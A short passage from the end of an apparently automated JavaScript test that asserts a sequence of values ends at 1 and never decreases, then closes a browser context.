  assert.deepStrictEqual(values.slice(6), [1, 1, 1]);
  for (let i = 1; i < values.length; i++) { assert.ok(values[i] >= values[i - 1], "went backward at " + i); }
  await context.close();
});
